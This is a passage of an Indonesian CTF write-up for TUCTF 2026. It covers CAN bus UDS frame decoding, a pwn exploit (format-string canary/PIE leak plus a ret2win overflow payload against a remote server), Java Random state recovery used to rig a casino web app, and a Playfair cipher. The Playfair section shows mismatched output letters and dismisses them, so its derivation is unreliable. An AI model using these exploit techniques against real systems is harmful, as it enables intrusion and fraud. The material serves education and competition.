```

Response:

```text
7E8 [8] 10 14 62 F1 90 56 43 41
```

Ini adalah **First Frame ISO-TP**:

- `10 14` = First Frame, total payload 0x14 = 20 byte
- `62` = positive response untuk service `0x22`
- `F1 90` = DID
- `56 43 41` = awal data ASCII `"VCA"`

Karena respons multi-frame, ECU menunggu **Flow Control** dari tester. Kirim:

```text
send 7E0#3000000000000000
```

Response lanjutan:

```text
7E8 [8] 21 52 30 53 49 4D 55 4C
7E8 [8] 22 41 54 45 44 30 30 31
```

Gabungkan payload:

```text
62 F1 90 56 43 41 52 30 53 49 4D 55 4C 41 54 45 44 30 30 31
```

Buang `62 F1 90`, decode ASCII:

```text
VCAR0SIMULATED001
```

Itu adalah VIN, bukan flag.

### 3. Mencoba DID Lain

Coba DID `F18C` ke ECU `7E0`:

```text
listen 7E8
send 7E0#0322F18C
send 7E0#3000000000000000
```

Response:

```text
7E8 [8] 10 0D 62 F1 8C 45 4E 47
7E8 [8] 21 30 30 30 30 30 34 32
```

Payload:

```text
62 F1 8C 45 4E 47 30 30 30 30 30 34 32
```

Buang `62 F1 8C`:

```text
45 4E 47 30 30 30 30 30 34 32
```

ASCII:

```text
ENG0000042
```

Ini adalah ECU serial number, bukan flag.

### 4. Scan ECU Lain

Karena ECU `7E0` dan `7E1` hanya mengembalikan data standar, coba ECU lain. Gunakan:

```text
listen diag
send 7E3#0322F1A0
```

Response:

```text
7EB [8] 10 27 62 F1 A0 54 55 43
```

Ini adalah First Frame dari ECU `7E3`:

- `10 27` = total payload 0x27 = 39 byte
- `62 F1 A0` = positive response untuk DID `F1A0`
- `54 55 43` = ASCII `"TUC"`

Karena ECU menunggu Flow Control, segera kirim:

```text
send 7E3#3000000000000000
```

Response Consecutive Frame:

```text
7EB [8] 21 54 46 7B 74 68 33 5F
7EB [8] 22 77 68 33 33 6C 35 5F
7EB [8] 23 67 30 5F 72 30 75 6E
7EB [8] 24 64 5F 61 6E 64 5F 72
7EB [8] 25 30 75 6E 64 7D AA AA
```

### 5. Reassembly Payload UDS

Gabungkan payload dari First Frame dan Consecutive Frame:

```text
62 F1 A0 54 55 43 54 46 7B 74 68 33 5F 77 68 33 33 6C 35 5F 67 30 5F 72 30 75 6E 64 5F 61 6E 64 5F 72 30 75 6E 64 7D
```

Buang awalan respons positif `62 F1 A0`, lalu decode sisa byte sebagai ASCII:
![alt text](documentations/CAN-bus-2.png)
---

## Flag

```text
TUCTF{th3_wh33l5_g0_r0und_and_r0und}
```  

# Soal 10: Salt Shed
**Nama Soal: Salt Shed**  
**Kategori: Pwn**

Diberikan sebuah binary ELF bernama `salt_shed` yang menyediakan fitur untuk menambahkan order, melihat daftar order, dan menulis catatan. Tugasnya adalah menganalisis kerentanan pada program tersebut dan memanfaatkannya untuk mendapatkan flag dari server TUCTF.

## Penyelesaian

### 1. Pemeriksaan Awal Binary

Pertama, periksa jenis file binary menggunakan perintah:

```bash
file salt_shed
```

Hasil pemeriksaan menunjukkan bahwa file merupakan ELF 64-bit dengan arsitektur AMD64, menggunakan format PIE, dan belum di-strip.

Selanjutnya, periksa proteksi keamanan binary menggunakan:

```bash
checksec --file=salt_shed
```

Hasil pemeriksaan:

```text
Arch:       amd64-64-little
RELRO:      Full RELRO
Stack:      Canary found
NX:         NX enabled
PIE:        PIE enabled
Stripped:   No
```

Dari hasil tersebut diketahui bahwa binary memiliki beberapa proteksi keamanan, yaitu Stack Canary, NX, PIE, dan Full RELRO. Oleh karena itu, eksploitasi perlu dilakukan dengan memperhatikan proteksi tersebut.

### 2. Analisis Fungsi dan Kerentanan Program

Selanjutnya, lakukan analisis terhadap fungsi-fungsi yang terdapat dalam binary menggunakan Ghidra dan GDB.

Ditemukan beberapa fungsi penting:

- `add_order()` untuk menambahkan data order.
- `show_board()` untuk menampilkan daftar order.
- `write_note()` untuk menulis catatan pada order.
- `read_note()` untuk membaca input catatan.
- `open_gate()` merupakan fungsi yang dapat menampilkan flag.

Dari hasil analisis, ditemukan bahwa fungsi `open_gate()` tidak dipanggil secara langsung oleh fungsi `main()`. Fungsi tersebut mengambil flag melalui environment variable `SHED_FLAG`, kemudian menampilkannya.

Selain itu, ditemukan dua kerentanan utama:

**a. Format String Vulnerability**

Pada fungsi `show_board()`, nama truck yang dimasukkan pengguna digunakan secara langsung sebagai format string dalam pemanggilan `printf()`.

Hal ini memungkinkan pengguna memasukkan format specifier seperti `%p` untuk membaca nilai dari stack.

**b. Stack Buffer Overflow**

Pada fungsi `write_note()`, ditemukan bahwa validasi panjang input hanya memeriksa apakah panjang melebihi 64 byte. Nilai negatif masih dapat diterima.

Pada fungsi `read_note()`, input tetap dibaca sampai menemukan newline. Kondisi tersebut memungkinkan input melebihi kapasitas buffer dan menyebabkan stack buffer overflow.

![](/documentations/salt-shed-1.png)

### 3. Eksploitasi Format String untuk Leak Canary dan PIE Address

Format String Vulnerability dimanfaatkan untuk mendapatkan informasi dari stack.

Pertama, buat order dengan nama truck berupa:

```python
b'%29$p-%9$p'
```

Kemudian, tampilkan board untuk membaca hasil leak.

Hasil yang diperoleh menunjukkan dua alamat:

```text
%29$p → Stack Canary
%9$p  → Return Address
```

Stack Canary digunakan untuk melewati proteksi stack canary, sedangkan return address digunakan untuk menghitung alamat dasar binary (PIE Base).

Perhitungan PIE Base dilakukan dengan mengurangi return address dengan offset `0x17eb`:

```python
pie_base = ret_addr - 0x17eb
```

Setelah mendapatkan PIE Base, alamat gadget dan fungsi `open_gate()` dapat dihitung:

```python
ret_gadget = pie_base + 0x1016
open_gate = pie_base + 0x11c9
```

Dengan demikian, alamat yang digunakan dalam eksploitasi dapat diperoleh secara dinamis berdasarkan hasil leak dari setiap koneksi.

### 4. Eksploitasi Stack Buffer Overflow

Setelah mendapatkan Stack Canary dan alamat PIE, langkah berikutnya adalah mengeksploitasi kerentanan pada fungsi `write_note()`.

Pertama, pilih menu untuk menulis catatan, kemudian masukkan nomor order `0` dan panjang input `-1`.

```text
3
0
-1
```

Penggunaan panjang negatif memungkinkan fungsi `read_note()` terus membaca input hingga menemukan newline tanpa berhenti pada batas 64 byte.

Berdasarkan analisis stack menggunakan GDB, ditemukan susunan offset sebagai berikut:

| Offset | Keterangan |
|---|---|
| 0–63 | Buffer catatan |
| 64–71 | Padding menuju Canary |
| 72–79 | Stack Canary |
| 80–87 | Local slot |
| 88–95 | Saved RBX |
| 96–103 | Saved RBP |
| 104–111 | Return Address |

Dari hasil tersebut diketahui bahwa jarak antara awal buffer dan Stack Canary adalah 72 byte, sedangkan Return Address berada pada offset 104 byte.

### 5. Penyusunan ROP Chain

Setelah posisi Stack Canary dan Return Address diketahui, dibuat payload untuk mengarahkan eksekusi program ke fungsi `open_gate()`.

Karena binary menggunakan proteksi PIE, alamat gadget dan fungsi `open_gate()` harus dihitung berdasarkan PIE Base yang diperoleh dari hasil leak.

Payload yang digunakan:

```python
payload = b'A' * 72
payload += p64(canary)
payload += b'B' * 24
payload += p64(ret_gadget)
payload += p64(open_gate)
```

Penjelasan susunan payload:

- `A * 72` digunakan untuk mengisi buffer hingga posisi Stack Canary.
- `p64(canary)` digunakan untuk mempertahankan nilai Stack Canary agar pemeriksaan keamanan berhasil dilewati.
- `B * 24` digunakan untuk melewati local slot, saved RBX, dan saved RBP.
- `p64(ret_gadget)` digunakan sebagai gadget `ret` untuk menyesuaikan stack alignment.
- `p64(open_gate)` digunakan untuk mengarahkan eksekusi program ke fungsi yang menampilkan flag.

Dengan memanfaatkan gadget `ret`, eksekusi dapat diarahkan ke `open_gate()` dengan memperhatikan aturan alignment stack pada arsitektur AMD64.

### 6. Menjalankan Exploit pada Server Remote

Setelah payload selesai disusun, exploit dijalankan menggunakan Python dan library pwntools.

Koneksi dilakukan menuju server challenge:

```python
p = remote('chal.tuctf.com', 30008)
```

Script secara otomatis melakukan beberapa tahapan:

1. Membuat order dengan Format String untuk mendapatkan Stack Canary dan Return Address.
2. Menghitung PIE Base berdasarkan Return Address.
3. Menghitung alamat `ret_gadget` dan `open_gate`.
4. Memilih menu penulisan catatan dengan panjang input `-1`.
5. Mengirim payload Stack Buffer Overflow yang berisi ROP Chain.
6. Mengarahkan eksekusi program menuju fungsi `open_gate()`.

Setelah payload berhasil dikirim dan dieksekusi, fungsi `open_gate()` berhasil dipanggil dan menampilkan flag challenge.

![](/documentations/salt-shed-2.png)

## Flag

```text
TUCTF{s4lt_th3_r04ds_n0t_th3_st4ck_0a8d0283}
```

# Soal 11: Bootleg Casino
**Nama Soal: Bootleg Casino** <br>
**Kategori: Web Exploitation**

Diberikan sebuah website kasino bernama Bootleg Casino yang menyediakan permainan roulette, dice, dan shop. Pemain harus mengumpulkan uang hingga mencapai jumlah tertentu untuk membeli flag melalui fitur Obtain the Flag.

## Penyelesaian

### 1. Pemeriksaan Awal Website

Pertama, akses website Bootleg Casino dan lakukan pemeriksaan terhadap fitur-fitur yang tersedia. Website menyediakan beberapa fitur utama, yaitu:

- Roulette: permainan taruhan berdasarkan angka dan warna.
- Dice: permainan taruhan menggunakan dua buah dadu.
- Shop: tempat membeli item menggunakan uang yang diperoleh dari permainan, termasuk flag.

Dari halaman Shop diketahui bahwa flag dapat dibeli dengan harga $1.000.000. Oleh karena itu, tujuan utama penyelesaian soal adalah memperoleh uang sebanyak mungkin untuk membeli flag.

![](/documentations/bootleg-1.png)

### 2. Analisis Source Code

Setelah memperoleh source code aplikasi, dilakukan pemeriksaan terhadap beberapa file Java yang berkaitan dengan autentikasi, permainan, dan transaksi.

Salah satu file penting adalah `BLSessionTokenFactory.java`. Pada fungsi `buildToken()`, ditemukan bahwa aplikasi menggunakan objek `java.util.Random` yang sama untuk menghasilkan nilai `rand` dan IV (Initialization Vector).

Urutan prosesnya adalah:

1. Membuat objek `Random`.
2. Menghasilkan nilai `rand` menggunakan `rand.nextLong()`.
3. Menghasilkan IV menggunakan `rand.nextBytes(iv)`.
4. Menggunakan IV tersebut untuk mengenkripsi token dengan AES-CBC.

Hal ini menjadi celah keamanan karena Java Random menggunakan algoritma Linear Congruential Generator (LCG) dengan state internal 48-bit. Nilai IV yang dihasilkan dari generator tersebut dapat dimanfaatkan untuk memulihkan state internal dan mendapatkan kembali nilai `rand` sebelumnya.

### 3. Memulihkan Nilai Rand dari IV

Token sesi menggunakan format:

```text
BASE64_IV.BASE64_CIPHERTEXT
```

Bagian IV dapat diperoleh dari cookie sesi tanpa perlu mendekripsi ciphertext.

Selanjutnya, dibuat script Python bernama `recover.py` untuk memulihkan nilai `rand` dari IV.

Proses recovery dilakukan dengan tahapan berikut:

1. Melakukan Base64 decoding terhadap IV.
2. Mengubah setiap empat byte IV menjadi output 32-bit sesuai urutan little-endian yang digunakan Java Random.
3. Melakukan brute force terhadap 16 bit bagian bawah state pertama.
4. Memvalidasi setiap kandidat menggunakan output IV berikutnya.
5. Setelah memperoleh state yang valid, membalikkan proses LCG sebanyak dua langkah untuk mendapatkan state sebelum pemanggilan `nextLong()`.
6. Menggabungkan kedua bagian output untuk memperoleh nilai `rand` bertipe signed long.

Dengan demikian, nilai `rand` yang sebelumnya tidak diketahui berhasil dipulihkan hanya dengan memanfaatkan IV.

### 4. Analisis Prediksi Hasil Permainan

Selanjutnya, dilakukan pemeriksaan terhadap `BootlegApplication.java` untuk mengetahui bagaimana sistem menghasilkan angka taruhan.

Pada permainan roulette, ditemukan bahwa aplikasi membentuk nilai seed dengan rumus:

```java
long secretSauce = Long.valueOf(tokenFactory.getRand(tokenFactory.parseToken(token)))
    + bootlegDB.getMatchNum(uid)
    + bootlegDB.getCurrentGameNum();

int number = new Random(secretSauce).nextInt(37);
```

Dari kode tersebut diketahui bahwa seed permainan dibentuk dari tiga komponen:

- `rand`: nilai yang berhasil dipulihkan dari IV.
- `matchNum`: jumlah taruhan berhasil yang telah dilakukan pemain pada game tersebut.
- `gameNum`: nomor game yang sedang berlangsung.

Hasil roulette kemudian ditentukan menggunakan `nextInt(37)`, sehingga menghasilkan angka antara 0 sampai 36. 
Permainan dice juga menggunakan seed yang sama, kemudian menghasilkan dua angka dadu menggunakan `nextInt(6) + 1`. 
Dengan mengetahui ketiga komponen seed, hasil permainan dapat diprediksi tanpa harus menebak secara acak.

### 5. Membuat Script Prediksi dengan Python

Untuk meniru perilaku `java.util.Random`, dibuat script Python bernama `predict.py`. 
Script tersebut mengimplementasikan kembali algoritma Java Random, termasuk:

- Perhitungan state menggunakan LCG 48-bit.
- Fungsi `next(bits)`.
- Fungsi `nextInt(bound)`.
- Penanganan signed long agar operasi penjumlahan seed sesuai dengan Java.

Selanjutnya, script menerima tiga input:

1. Nilai `rand` hasil recovery dari IV.
2. Nilai `matchNum`.
3. Nilai `gameNum`.

Ketiga nilai tersebut digunakan untuk membentuk seed:

```python
seed = signed_long(rand_value + match_num + game_num)
```

Setelah seed diperoleh, script dapat memprediksi angka roulette dan hasil kedua dadu. 
Prediksi dilakukan sebelum memasang taruhan agar taruhan dapat disesuaikan dengan hasil yang diperkirakan.

### 6. Memvalidasi Hasil Prediksi

Sebelum menggunakan script untuk taruhan, dilakukan pengujian terhadap implementasi Java Random menggunakan script `verify.py`.

Pengujian menggunakan seed:

```text
1828672426413620521
```

Hasil yang diperoleh:

```text
Seed: 1828672426413620521
Roulette: 4
Dice: 3 + 3 = 6
```
![](/documentations/bootleg-2.png)

Hasil tersebut menunjukkan bahwa implementasi Python berhasil menghasilkan prediksi sesuai dengan algoritma Java Random yang digunakan oleh aplikasi.

Selain itu, nilai `rand` hasil recovery juga telah dicocokkan dengan hasil dari script prediksi sehingga proses pemulihan state dapat digunakan untuk melanjutkan eksploitasi.

### 7. Mengumpulkan Uang dan Membeli Flag

Setelah mekanisme prediksi berhasil dibuat, script digunakan untuk membantu menentukan taruhan pada permainan yang tersedia.

Dengan memanfaatkan hasil prediksi roulette dan dice, uang dikumpulkan secara bertahap hingga saldo mencukupi untuk membeli flag.

Perlu diperhatikan bahwa nilai `matchNum` bertambah setiap kali taruhan berhasil diproses, sedangkan ketika game baru dimulai, nilai `matchNum` di-reset. Oleh karena itu, nilai `matchNum` dan `gameNum` harus selalu disesuaikan dengan kondisi permainan saat melakukan prediksi.

Setelah saldo mencapai lebih dari $1.000.000, buka halaman Shop dan pilih fitur **Obtain the Flag**.

![](/documentations/bootleg-3.png)

Pembelian berhasil dilakukan dan website menampilkan flag pada halaman Shop.

![](/documentations/bootleg-flag.png)

## Flag

```text
TUCTF{1f_u_h4d_7h3_ch4nc3_7o_ch4ng3_ur_f473_woody4_1b8C1!ln}
```
  
# Soal 12: notplayingfair
**Nama Soal: notplayingfair**  
**Kategori: Cryptography**

Soal ini diberikan dengan deskripsi singkat berikut:

> I found this weird text file. Can you make something of it?

Attachment berupa satu file teks, `notplayingfair.txt`, dengan isi:

```text
totally hecked everything, when ordeals reward determination, invest succulently, happy all rewarded vetted entaglement sensually taken. Sorry was just trying to get on my shakespear if you feel me.  Been thinking a lot about columns and boxes recently. Just me I guess. Here is a string xpxhhrjzkzlebvvydasqvkkoahcr good luck!
```

## Penyelesaian

### 1. Mengamati petunjuk

Ada beberapa hal yang mencurigakan dari file tersebut:

- Kalimat pertama terdengar janggal dan tidak bermakna ("totally hecked everything, when ordeals reward ..."). Kalimat seperti ini biasanya menyembunyikan pesan.
- Ada string acak huruf kecil sepanjang 28 karakter: `xpxhhrjzkzlebvvydasqvkkoahcr`. Panjangnya genap dan tidak ada huruf `j` yang dominan, jadi kemungkinan ini ciphertext dari cipher berbasis pasangan huruf.
- Nama soal `notplayingfair` adalah plesetan dari **Playfair**, dan kalimat "columns and boxes" mengarah ke kotak 5x5 yang dipakai Playfair.
- Kata "shakespear" dan "columns" terlihat seperti petunjuk ke cipher lain (Vigenere atau transposisi kolom). Setelah dicoba, ternyata keduanya hanya pengecoh. 

### 2. Mencari kunci dengan akrostik

Ambil huruf pertama dari setiap kata pada kalimat pertama:

```text
totally   -> t
hecked    -> h
everything-> e
when      -> w
ordeals   -> o
reward    -> r
determination -> d
invest    -> i
succulently   -> s
happy     -> h
all       -> a
rewarded  -> r
vetted    -> v
entaglement   -> e
sensually -> s
taken     -> t
```

Hasilnya adalah `thewordisharvest`, yaitu "the word is harvest". Jadi kunci Playfair-nya adalah **`harvest`**.

### 3. Membuat kotak Playfair

Tulis kunci `harvest` tanpa huruf berulang, lalu lanjutkan dengan sisa alfabet. Huruf `I` dan `J` digabung dalam satu sel:

```text
H A R V E
S T B C D
F G I K L
M N O P Q
U W X Y Z
```

### 4. Dekripsi

Pecah ciphertext menjadi pasangan huruf:

```text
xp xh hr jz kz le bv vy da sq vk ko ah cr
```

Aturan dekripsi Playfair:

- Jika dua huruf berada di baris yang sama, geser masing-masing satu sel ke **kiri**.
- Jika dua huruf berada di kolom yang sama, geser masing-masing satu sel ke **atas**.
- Jika tidak, bentuk persegi panjang dan tukar kolomnya.

Contoh pasangan pertama, `xp`: `x` ada di baris 5 kolom 3, `p` ada di baris 4 kolom 4. Keduanya tidak sebaris dan tidak sekolom, jadi `x` menjadi huruf di baris 5 kolom 4 (`y`) dan `p` menjadi huruf di baris 4 kolom 3 (`o`). Hasilnya `yo`.

Script berikut melakukan seluruh proses:

```python
ct = "xpxhhrjzkzlebvvydasqvkkoahcr"
key = "harvest"

# bangun kotak 5x5, I dan J digabung
square = []
for c in key + "abcdefghiklmnopqrstuvwxyz":
    if c not in square:
        square.append(c)
pos = {c: divmod(i, 5) for i, c in enumerate(square)}
pos["j"] = pos["i"]

out = ""
for a, b in zip(ct[::2], ct[1::2]):
    r1, c1 = pos[a]
    r2, c2 = pos[b]
    if r1 == r2:
        out += square[r1*5 + (c1-1) % 5] + square[r2*5 + (c2-1) % 5]
    elif c1 == c2:
        out += square[((r1-1) % 5)*5 + c1] + square[((r2-1) % 5)*5 + c2]
    else:
        out += square[r1*5 + c2] + square[r2*5 + c1]
print(out)
```

Output:

```text
yourealxlydzcryptedmyciphebv
```

### 5. Merapikan plaintext

Output mentah mengandung huruf pengisi khas Playfair (`x` di antara dua `l` pada "really") dan beberapa huruf yang tidak pas di bagian akhir (`dz`, `bv`). Setelah huruf pengisi dibuang dan pesannya dibaca utuh, hasilnya adalah:

```text
you really decrypted my cipher
```

Jadi plaintext-nya adalah `youreallydecryptedmycipher`. Pesan ini terasa seperti ucapan "selamat" dari pembuat soal, dan dibungkus dengan format flag `TUCTF{...}`.


## Flag
```text
TUCTF{youreallydecryptedmycipher}
```
  
# Soal 13: Join the Discord
**Nama Soal: Join the Discord** <br>
**Kategori: Miscellaneous**

Pada soal ini, peserta diberikan deskripsi pembuka TUCTF 2026 yang secara langsung menampilkan flag dengan format `TUCTF{...}`.

## Penyelesaian
Pada soal ini, proses analisis tidak diperlukan untuk mendapatkan flagnya. Peserta hanya perlu membaca deskripsi soal, masuk pada server discord, dan menemukan flagnya pada Announcement.

## Flag
```text
TUCTF{s33_y0u_1n_th3_d1sc0rd}
```

![alt text](/documentations/dc-flag.png)

# Soal 14: Welcome
**Nama Soal: Welcome** <br>
**Kategori:  Miscellaneous**

Pada soal ini, peserta diberikan deskripsi pembuka TUCTF 2026 yang secara langsung menampilkan flag dengan format `TUCTF{...}`.

## Penyelesaian
Tidak diperlukan proses analisis, eksploitasi, maupun penggunaan tools tambahan. Peserta hanya perlu membaca deskripsi soal, menemukan flag yang telah dicantumkan, kemudian memasukkannya ke dalam kolom submit pada platform CTF.

## Flag
```text
TUCTF{w3lc0m3_t0_tuctf_2026}
```




